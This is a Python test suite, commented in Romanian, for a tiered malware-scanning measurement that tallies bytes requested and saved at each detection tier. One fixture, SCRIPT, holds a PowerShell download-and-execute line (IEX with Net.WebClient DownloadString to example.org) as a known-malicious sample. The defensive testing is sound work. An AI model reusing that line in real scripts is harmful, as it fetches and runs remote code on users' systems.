"""
Testul de putere: de la fișiere la bilanțul de octeți al fiecărei trepte.

Corpusul e construit aici, la fel ca la testul oracolului: texte, două reguli
inventate și un script într-o arhivă AES. Ce ar strica o greșeală, fără să se
vadă:

    1. octeți numărați greșit: o treaptă ar rămâne sau ar ieși degeaba;
    2. un fișier prins la T2 de o regulă pe care fișierul întreg n-o aprinde;
    3. un conținut pus în alt braț sau judecat cu alt motor decât oracolul.
"""

import csv
import json
from dataclasses import replace
from fractions import Fraction

import pytest

from app.analysis import Decision
from app.analysis.params import ALPHA_GRID, ORACLE, PARAMETER_SETS, ROBUSTNESS_LOW
from app.analysis.version import current_version
from app.analysis.yara_scan import ScanFailure, YaraScan
from app.tests.test_oracol import PASSWORD, aes_archive, sha, table
from measurements import oracol, putere, putere_bilant
from measurements.oracol import read_table, table_fingerprint
from measurements.putere import BUDGETS, PowerTestError, read_dispositions
from measurements.putere_bilant import Content, Policy, Sent, balance, evaluate, load_contents, walk
from pdp import decode_vector, extract_vector

WIDE, NARROW = BUDGETS
KIB = 1024

RULESET = """rule marcaj { strings: $s = "MARKER" condition: $s }

rule tacere { strings: $s = "MARKER" condition: not $s and filesize > 290KB }
"""

# Două semne puternice, deci T1 închide singură; restul e un comentariu lung.
SCRIPT = b"IEX (New-Object Net.WebClient).DownloadString('http://example.org/a')\n" + b"# text obisnuit\n" * 20_000
AT_START = b"MARKER" + b"." * 299_994
IN_THE_MIDDLE = b"." * 150_000 + b"MARKER" + b"." * 100_000
QUIET = b"." * 200_000
SMALL = b"MARKER" + b"." * 39_994           # sare peste T2 la 64 KiB, nu și la 16
KNOWN = b"MARKER, dar in RDS" + b"." * 100_000


class Run:
    """Fișierele unei rulări complete; un test strică unul, apoi rulează."""

    def __init__(self, root, monkeypatch):
        self.root = root
        self.monkeypatch = monkeypatch
        self.contents = {
            SCRIPT: ("ps1", "known_malicious"),
            AT_START: ("bin", "known_malicious"),
            IN_THE_MIDDLE: ("bin", "unknown"),
            QUIET: ("bin", "unknown"),
            SMALL: ("bin", "unknown"),
            KNOWN: ("bin", "known_software"),
        }
        self.events = [
            {"run_id": "rulare", "sha256": sha(data), "reputation": {"disposition": disposition}}
            for data, (_, disposition) in self.contents.items()
        ]
        # Un fișier dispărut înaintea hash-ului nu are ce conținut să numească.
        self.events.append({"run_id": "rulare", "sha256": None, "reputation": None})

        (root / "reguli.yar").write_bytes(RULESET.encode())
        for module in (oracol, putere, putere_bilant):
            monkeypatch.setattr(module, "RULESET_SHA256", sha(RULESET.encode()))
        monkeypatch.setenv(oracol.PASSWORD_VARIABLE, PASSWORD)
        self.write()

    def path(self, name):
        return self.root / name

    def write(self):
        sources = []
        for number, data in enumerate(self.contents):
            archived = data == SCRIPT
            path = self.path(f"{number}.dat")
            path.write_bytes(aes_archive(data) if archived else data)
            sources.append((sha(data), str(path), "arhiva_aes" if archived else "fisier"))

        self.path("manifest.csv").write_bytes(table("sha256", [(sha(data),) for data in self.contents]))
        self.path("extensii.csv").write_bytes(table("sha256,extensie,clasa", [
            (sha(data), extension, oracol.extension_class(extension))
            for data, (extension, _) in self.contents.items()
        ]))
        self.path("surse.csv").write_bytes(table("sha256,cale,ambalaj", sources))
        self.path("evenimente.json").write_text(json.dumps({"events": self.events}), encoding="utf-8")
        self.register()

    def register(self, without=""):
        values = [
            current_version().fingerprint, sha(RULESET.encode()), *putere.code_fingerprints().values(),
            *(
                table_fingerprint(self.path(name)) for name in ("extensii.csv", "evenimente.json", "verdicte.csv")
                if self.path(name).exists()
            ),
        ]
        self.path("test.md").write_text("\n".join(value for value in values if value != without), encoding="utf-8")

    def inputs(self):
        return [
            "--preregistration", str(self.path("test.md")), "--manifest", str(self.path("manifest.csv")),
            "--extensions", str(self.path("extensii.csv")), "--sources", str(self.path("surse.csv")),
            "--ruleset", str(self.path("reguli.yar")),
        ]

    def judge(self):
        assert oracol.main([*self.inputs(), "--output", str(self.path("verdicte.csv"))]) == 0
        self.register()

    def measure(self):
        return putere.main([
            *self.inputs(), "--events", str(self.path("evenimente.json")),
            "--output", str(self.path("regiuni.csv")),
        ])

    def weigh(self):
        return putere_bilant.main([
            "--preregistration", str(self.path("test.md")), "--verdicts", str(self.path("verdicte.csv")),
            "--regions", str(self.path("regiuni.csv")), "--output", str(self.path("bilant.csv")),
        ])

    def rows(self, name):
        with open(self.path(name), encoding="utf-8", newline="") as opened:
            return list(csv.DictReader(opened))

    def edit(self, name, data, **changes):
        """Schimbă valori pe rândul unui conținut, ca un tabel stricat de mână."""
        rows = self.rows(name)
        next(row for row in rows if row["sha256"] == sha(data)).update(changes)
        self.path(name).write_bytes(putere.to_csv(tuple(rows[0]), rows))
        self.register()


@pytest.fixture
def run(tmp_path, monkeypatch):
    return Run(tmp_path, monkeypatch)


@pytest.fixture
def measured(run):
    run.judge()
    assert run.measure() == 0
    return run


# --- Măsurătoarea ----------------------------------------------------------------

def test_each_content_that_passes_t0_is_measured_at_every_budget(run):
    assert run.measure() == 0
    rows = {row["sha256"]: row for row in run.rows("regiuni.csv")}

    assert list(rows) == sorted(sha(data) for data in run.contents if data != KNOWN)
    assert {data: [rows[sha(data)][f"{name}_{budget}"] for budget in BUDGETS for name in ("octeti", "reguli")]
            for data in (AT_START, IN_THE_MIDDLE, QUIET, SMALL)} == {
        AT_START: ["65536", "marcaj", "16384", "marcaj"],
        IN_THE_MIDDLE: ["65536", "", "16384", ""],
        QUIET: ["65536", "", "16384", ""],
        SMALL: ["", "", "16384", "marcaj"],
    }


def test_a_row_names_its_engine_and_its_content(run):
    run.measure()
    row = next(row for row in run.rows("regiuni.csv") if row["sha256"] == sha(SCRIPT))

    assert tuple(row) == putere.COLUMNS
    assert row["versiune_motor"] == str(current_version())
    assert row["amprenta_rulesetului"] == sha(RULESET.encode())
    assert (row["dispozitie"], row["dimensiune"]) == ("known_malicious", str(len(SCRIPT)))


def test_a_second_measurement_gives_the_same_bytes(run):
    run.measure()
    first = run.path("regiuni.csv").read_bytes()
    run.path("regiuni.csv").unlink()
    run.measure()

    assert run.path("regiuni.csv").read_bytes() == first
    assert b"\r" not in first


def test_a_match_at_the_edge_of_a_region_is_kept_apart(run):
    # Șirul se termină odată cu regiunea head: octetul de după el n-a fost primit.
    data = b"." * (WIDE // 2 - 6) + b"MARKER" + b"." * 100_000
    run.contents[data] = ("bin", "unknown")
    run.events.append({"run_id": "rulare", "sha256": sha(data), "reputation": {"disposition": "unknown"}})
    run.write()

    assert run.measure() == 0
    row = next(row for row in run.rows("regiuni.csv") if row["sha256"] == sha(data))
    assert (row[f"reguli_{WIDE}"], row[f"reguli_nedovedite_{WIDE}"]) == ("", "marcaj")


def test_a_failed_scan_is_a_row_with_its_cause(run, monkeypatch):
    failed = YaraScan(None, failure=ScanFailure.TIMEOUT, detail="peste 180 s")
    monkeypatch.setattr(putere, "scan_regions", lambda *_: failed)

    assert run.measure() == 0
    causes = {row["sha256"]: row[f"scanare_nereusita_{WIDE}"] for row in run.rows("regiuni.csv")}
    assert causes[sha(AT_START)] == "expirare: peste 180 s"
    assert causes[sha(SMALL)] == ""


def test_a_defect_stops_the_measurement_and_names_the_content(run, monkeypatch):
    def broken(*_):
        raise ZeroDivisionError("defect")

    monkeypatch.setattr(putere, "scan_regions", broken)

    with pytest.raises(ZeroDivisionError) as caught:
        run.measure()

    assert "la conținutul" in caught.value.__notes__[0]
    assert not run.path("regiuni.csv").exists()


def test_the_sample_password_and_paths_stay_on_the_host(run, capsys):
    before = {path.name for path in run.root.iterdir()}
    run.measure()
    out, err = capsys.readouterr()

    assert {path.name for path in run.root.iterdir()} - before == {"regiuni.csv"}
    assert PASSWORD not in out + err and str(run.root) not in out + err
    assert str(run.root).encode() not in run.path("regiuni.csv").read_bytes()
    assert "marcaj" not in out + err        # mersul, nu rezultatele


# --- Intrările greșite ale măsurătorii ---------------------------------------------

def test_the_code_of_the_whole_test_is_preregistered():
    assert list(putere.code_fingerprints()) == [
        "amprenta lui regiuni.py", "amprenta lui putere.py", "amprenta lui putere_bilant.py",
    ]


def assert_not_measured(run, capsys, reason):
    assert run.measure() == 1
    assert reason in capsys.readouterr().err
    assert not run.path("regiuni.csv").exists()


@pytest.mark.parametrize("position", range(len(putere.code_fingerprints()) + 5))
def test_nothing_is_measured_before_every_input_is_preregistered(run, capsys, position):
    values = run.path("test.md").read_text(encoding="utf-8").split("\n")
    if position == len(values):
        run.path("test.md").unlink()
        return assert_not_measured(run, capsys, "Pre-înregistrarea")

    run.register(without=values[position])
    assert_not_measured(run, capsys, "nu conține amprenta")


@pytest.mark.parametrize("text", ["", "[]", "{}", '{"events": 5}', '{"events": [{"sha256": "a"}]}', '{"events": [5]}'])
def test_a_file_that_is_not_an_event_export_is_refused(run, capsys, text):
    run.path("evenimente.json").write_text(text, encoding="utf-8")
    run.register()

    assert_not_measured(run, capsys, "nu e un export de evenimente")


@pytest.mark.parametrize("change, reason", [
    ({"run_id": "alta"}, "unei singure rulări"),
    ({"reputation": {"disposition": "reputation_unavailable"}}, "reputation_unavailable"),
    ({"reputation": {"disposition": None}}, "dispoziția None"),
    ({"reputation": {"disposition": "known_software"}}, "două dispoziții"),
    ({"sha256": "f" * 64}, "1 diferă"),
])
def test_events_that_do_not_describe_the_corpus_are_refused(run, capsys, change, reason):
    run.events.append({**run.events[0], **change})
    run.write()

    assert_not_measured(run, capsys, reason)


def test_a_content_without_events_is_refused(run, capsys):
    del run.events[0]
    run.write()

    assert_not_measured(run, capsys, "nu are aceleași conținuturi")


def test_no_events_at_all_are_refused(tmp_path):
    path = tmp_path / "evenimente.json"
    path.write_text('{"events": []}', encoding="utf-8")

    with pytest.raises(PowerTestError, match="nu 0"):
        read_dispositions(path)


def test_a_content_seen_on_several_machines_counts_once(run):
    run.events.append(dict(run.events[0]))
    run.write()

    assert run.measure() == 0
    assert len(run.rows("regiuni.csv")) == 5


def test_tables_are_never_overwritten(measured, capsys):
    before = measured.path("regiuni.csv").read_bytes()
    assert measured.measure() == 1
    assert measured.path("regiuni.csv").read_bytes() == before

    assert "există deja" in capsys.readouterr().err

    assert measured.weigh() == 0
    before = measured.path("bilant.csv").read_bytes()
    assert measured.weigh() == 1
    assert measured.path("bilant.csv").read_bytes() == before
    assert "nu se rescrie" in capsys.readouterr().err


def test_a_missing_password_is_refused_before_the_measurement(run, capsys):
    run.monkeypatch.delenv(oracol.PASSWORD_VARIABLE)

    assert_not_measured(run, capsys, oracol.PASSWORD_VARIABLE)


# --- Bilanțul, de la capăt la capăt --------------------------------------------------

def decisive(run):
    return {row["treapta"]: row for row in run.rows("bilant.csv") if row["hotaraste"] == "da"}


def test_the_balance_is_the_one_counted_by_hand(measured):
    assert measured.weigh() == 0
    rows = decisive(measured)
    total = sum(len(data) for data in measured.contents if data != KNOWN)

    # T1 cere 1 KiB pentru fiecare și scapă de scriptul întreg.
    assert rows["T1"] == {
        "hotaraste": "da", "treapta": "T1", "brat": "rece", "theta": "10", "alpha": "1", "plafon": "",
        "scara_fara": "T0-T3", "continuturi": "5", "cereri": "5",
        "inchise_malitios": "1", "inchise_nedetectat": "0", "ratari": "0",
        "octeti_fara": str(total), "octeti_cu": str(total - len(SCRIPT) + 5 * KIB),
        "economie": str(len(SCRIPT) - 5 * KIB),
        "cel_mai_mare_inchis": sha(SCRIPT), "economie_fara_el": str(-4 * KIB), "putere": "nu",
    }
    # Fără T1, scriptul ajunge și el la T2, care îl închide pe structură.
    assert rows["T2"]["scara_fara"] == "T0-T3"
    assert rows["T2"]["cereri"] == "4"
    assert rows["T2"]["inchise_malitios"] == "2"
    assert rows["T2"]["economie"] == str(len(SCRIPT) + len(AT_START) - 4 * (WIDE + KIB))
    assert rows["T2"]["cel_mai_mare_inchis"] == sha(SCRIPT)
    assert rows["T2"]["economie_fara_el"] == str(len(AT_START) - 3 * (WIDE + KIB))


def test_every_context_row_is_there_once_and_only_two_decide(measured):
    measured.weigh()
    rows = measured.rows("bilant.csv")
    keys = [(row["treapta"], row["brat"], row["theta"], row["alpha"], row["plafon"]) for row in rows]

    # T1 nu depinde de plafon; T2 are câte un rând la fiecare.
    assert len(set(keys)) == len(keys) == 2 * len(PARAMETER_SETS) * len(ALPHA_GRID) * (1 + len(BUDGETS))
    assert [key for key, row in zip(keys, rows) if row["hotaraste"] == "da"] == [
        ("T1", "rece", "10", "1", ""), ("T2", "rece", "10", "1", str(WIDE)),
    ]


def test_the_warm_arm_has_no_known_threats(measured):
    measured.weigh()
    warm = [row for row in measured.rows("bilant.csv") if row["brat"] == "semiînzestrat"]

    assert {row["continuturi"] for row in warm} == {"3"}


def test_the_balance_can_be_redone_from_the_tables_alone(measured):
    measured.weigh()
    first = measured.path("bilant.csv").read_bytes()
    for path in measured.root.glob("*.dat"):
        path.unlink()
    measured.path("bilant.csv").unlink()

    assert measured.weigh() == 0
    assert measured.path("bilant.csv").read_bytes() == first


# --- Drumul unui conținut și aritmetica -------------------------------------------------

def content(name, size, data=b"text", extension="txt", oracle="nedetectat", rules=(), region=WIDE):
    return Content(
        sha256=sha(name.encode()), size=size, disposition="unknown",
        vector=decode_vector(extract_vector(data, extension)),
        oracle={params.theta: oracle for params in PARAMETER_SETS},
        sent={budget: Sent(min(region, budget), tuple(rules)) if size > budget else None for budget in BUDGETS},
    )


def caught_at_t1(name, size):
    return content(name, size, SCRIPT[:200], "ps1", "malițios")


def caught_at_t2(name, size, region=WIDE):
    return content(name, size, oracle="malițios", rules=["marcaj"], region=region)


def test_a_content_pays_for_every_request_until_it_is_closed():
    policy = Policy()

    assert walk(content("a", 10**6), (), policy).size == 10**6
    assert walk(content("a", 10**6), ("T1",), policy).size == 10**6 + KIB
    assert walk(content("a", 10**6), ("T1", "T2"), policy).size == 10**6 + 2 * KIB + WIDE
    assert walk(caught_at_t1("a", 10**6), ("T1", "T2"), policy).size == KIB
    assert walk(caught_at_t2("a", 10**6), ("T1", "T2"), policy).size == 2 * KIB + WIDE


def test_a_small_file_skips_t2_for_free():
    step = walk(caught_at_t2("a", WIDE), ("T1", "T2"), Policy())

    assert (step.size, step.tiers, step.closed_by) == (WIDE + KIB, ("T1",), None)


def test_silence_at_t2_closes_nothing_under_the_strict_point():
    step = walk(content("a", 10**6), ("T2",), Policy())

    assert (step.closed_by, step.decision) == (None, None)


def test_a_tier_must_save_bytes_even_without_its_largest_file():
    others = [content(str(number), 10**6) for number in range(3)]
    one = balance([caught_at_t1("mare", 10**6), *others], (), "T1", Policy())
    two = balance([caught_at_t1("mare", 10**6), caught_at_t1("mic", 10**5), *others], (), "T1", Policy())

    assert (one.saved, one.saved_without_largest, one.power) == (10**6 - 4 * KIB, -3 * KIB, False)
    assert (two.saved, two.saved_without_largest, two.power) == (
        10**6 + 10**5 - 5 * KIB, 10**5 - 4 * KIB, True,
    )


def test_losing_bytes_overall_is_not_power_even_if_the_rest_saves():
    # Cel mai mare fișier costă la T2 mai mult decât întreg; celălalt, mai puțin.
    largest, other = caught_at_t2("a", WIDE + 4), caught_at_t2("b", WIDE + 3, region=WIDE - 1500)
    result = balance([largest, other], (), "T2", Policy())

    assert (result.saved, result.saved_without_largest, result.power) == (-541, 479, False)


def test_saving_exactly_nothing_is_not_power():
    # Al doilea fișier închis acoperă la octet cererile celorlalte.
    contents = [caught_at_t1("mare", 10**6), caught_at_t1("mic", 2 * KIB), content("deschis", 5)]
    result = balance(contents, (), "T1", Policy())

    assert (result.saved_without_largest, result.power) == (0, False)


def test_a_tier_that_closes_nothing_has_no_power():
    result = balance([content("a", 10**6)], (), "T1", Policy())

    assert (result.closed, result.largest, result.saved, result.power) == ((), None, -KIB, False)


def test_an_empty_arm_has_no_power():
    assert balance([], (), "T1", Policy()).power is False


def test_t2_is_not_credited_with_what_t1_closes():
    contents = [caught_at_t1("a", 10**6), caught_at_t2("b", 10**6), caught_at_t2("c", 10**6)]
    result = balance(contents, ("T1",), "T2", Policy())

    assert [item.sha256 for item, _ in result.closed] == [contents[1].sha256, contents[2].sha256]
    assert result.requests == 2
    assert result.saved == 2 * (10**6 - WIDE - KIB)


def test_the_largest_file_does_not_depend_on_the_order():
    contents = [caught_at_t2("a", 10**6, region=100), caught_at_t2("b", 10**6, region=50_000)]
    forward, backward = balance(contents, (), "T2", Policy()), balance(contents[::-1], (), "T2", Policy())

    assert forward.largest == backward.largest
    assert forward.saved_without_largest == backward.saved_without_largest


def test_t2_is_judged_on_the_ladder_that_is_left():
    quiet = content("tacut", 10**6)
    strong = [caught_at_t1("a", 10**6), caught_at_t1("b", 10**6), quiet]
    weak = [caught_at_t2("a", 10**6), quiet]

    assert {row["scara_fara"] for row in evaluate(strong) if row["treapta"] == "T2"} == {"T0-T1-T3"}
    assert {row["scara_fara"] for row in evaluate(weak) if row["treapta"] == "T2"} == {"T0-T3"}


# --- α și contrazicerile --------------------------------------------------------------

def test_a_relaxed_alpha_closes_early_and_counts_what_it_misses():
    contents = [content("curat", 10**6), caught_at_t2("ratat", 10**6)]
    result = balance(contents, (), "T1", Policy(alpha=Fraction(1, 2)))

    assert [decision for _, decision in result.closed] == [Decision.NOT_DETECTED] * 2
    assert result.missed == 1


def test_a_miss_at_the_strict_point_is_a_defect(monkeypatch):
    monkeypatch.setattr(
        putere_bilant, "judge", lambda *_, **__: type("J", (), {"decision": Decision.NOT_DETECTED}),
    )

    with pytest.raises(PowerTestError, match="T1 închide nedetectat, oracolul spune malițios"):
        walk(caught_at_t2("a", 10**6), ("T1",), Policy())


@pytest.mark.parametrize("alpha", ALPHA_GRID)
def test_a_threat_the_oracle_does_not_confirm_is_a_defect(alpha):
    wrong = replace(caught_at_t1("a", 10**6), oracle={10: "nedetectat"})

    with pytest.raises(PowerTestError, match="T1 închide malițios, oracolul spune nedetectat"):
        walk(wrong, ("T1",), Policy(alpha=alpha))


def test_the_verdict_is_compared_at_its_own_threshold():
    # Un singur semn puternic: malițios la 5, nedetectat la 10.
    one_sign = replace(
        content("a", 10**6, b"IEX (Get-Date)\n", "ps1"), oracle={5: "malițios", 10: "nedetectat"},
    )

    assert walk(one_sign, ("T1",), Policy(ROBUSTNESS_LOW)).decision is Decision.MALICIOUS
    assert walk(one_sign, ("T1",), Policy(ORACLE)).closed_by is None


# --- Tabele greșite la bilanț -----------------------------------------------------------

def assert_not_weighed(run, capsys, reason):
    assert run.weigh() == 1
    assert reason in capsys.readouterr().err
    assert not run.path("bilant.csv").exists()


@pytest.mark.parametrize("name, data, changes, reason", [
    ("regiuni.csv", AT_START, {f"reguli_{WIDE}": "marcaj;alta"}, "s-a potrivit alta"),
    ("regiuni.csv", AT_START, {"dimensiune": ""}, "nu e un număr de octeți"),
    ("regiuni.csv", AT_START, {"dimensiune": "-5"}, "nu e un număr de octeți"),
    ("regiuni.csv", AT_START, {"dimensiune": "3_00"}, "nu e un număr de octeți"),
    ("regiuni.csv", AT_START, {"dimensiune": "²"}, "nu e un număr de octeți"),
    ("regiuni.csv", AT_START, {f"octeti_{WIDE}": "x"}, "nu e un număr de octeți"),
    ("regiuni.csv", AT_START, {f"octeti_{WIDE}": "65537"}, "peste plafonul"),
    ("regiuni.csv", AT_START, {f"octeti_{WIDE}": "", f"reguli_{WIDE}": ""}, "nu se potrivește cu mărimea"),
    ("regiuni.csv", SMALL, {f"octeti_{WIDE}": "100"}, "nu se potrivește cu mărimea"),
    ("regiuni.csv", SMALL, {f"reguli_{WIDE}": "marcaj"}, "nu se potrivește cu mărimea"),
    ("regiuni.csv", AT_START, {"dispozitie": "known_software"}, "nu trece de T0"),
    ("regiuni.csv", AT_START, {"versiune_motor": "1+abc"}, "alt motor"),
    ("regiuni.csv", AT_START, {"amprenta_rulesetului": "0" * 64}, "alt motor"),
    ("regiuni.csv", AT_START, {"sha256": "f" * 64}, "nu are verdict"),
    ("verdicte.csv", AT_START, {"versiune_motor": "1+abc"}, "alt motor"),
    ("verdicte.csv", AT_START, {"verdict_theta_10": "analysis_failed"}, "nu are un verdict"),
    ("verdicte.csv", AT_START, {"scanare_nereusita": "expirare"}, "nu are un verdict"),
    ("verdicte.csv", AT_START, {"vector_t1": "zz"}, "vectorul nu se poate citi"),
    ("verdicte.csv", AT_START, {"vector_t1": "ff"}, "vectorul nu se poate citi"),
    ("verdicte.csv", SCRIPT, {"verdict_theta_10": "nedetectat"}, "închide malițios, oracolul spune nedetectat"),
], ids=range(20))     # altfel pytest pune fișierele întregi în numele testelor
def test_a_wrong_table_gives_no_balance(measured, capsys, name, data, changes, reason):
    measured.edit(name, data, **changes)

    assert_not_weighed(measured, capsys, reason)


def test_another_verdict_table_is_not_the_preregistered_one(measured, capsys):
    measured.register(without=table_fingerprint(measured.path("verdicte.csv")))

    assert_not_weighed(measured, capsys, "amprenta tabelului de verdicte")


def test_the_measured_tables_load_as_written(measured):
    contents = load_contents(measured.path("verdicte.csv"), measured.path("regiuni.csv"))

    assert len(contents) == len(read_table(measured.path("regiuni.csv"), ())) == 5
    assert {item.sha256: item.size for item in contents}[sha(SMALL)] == len(SMALL)
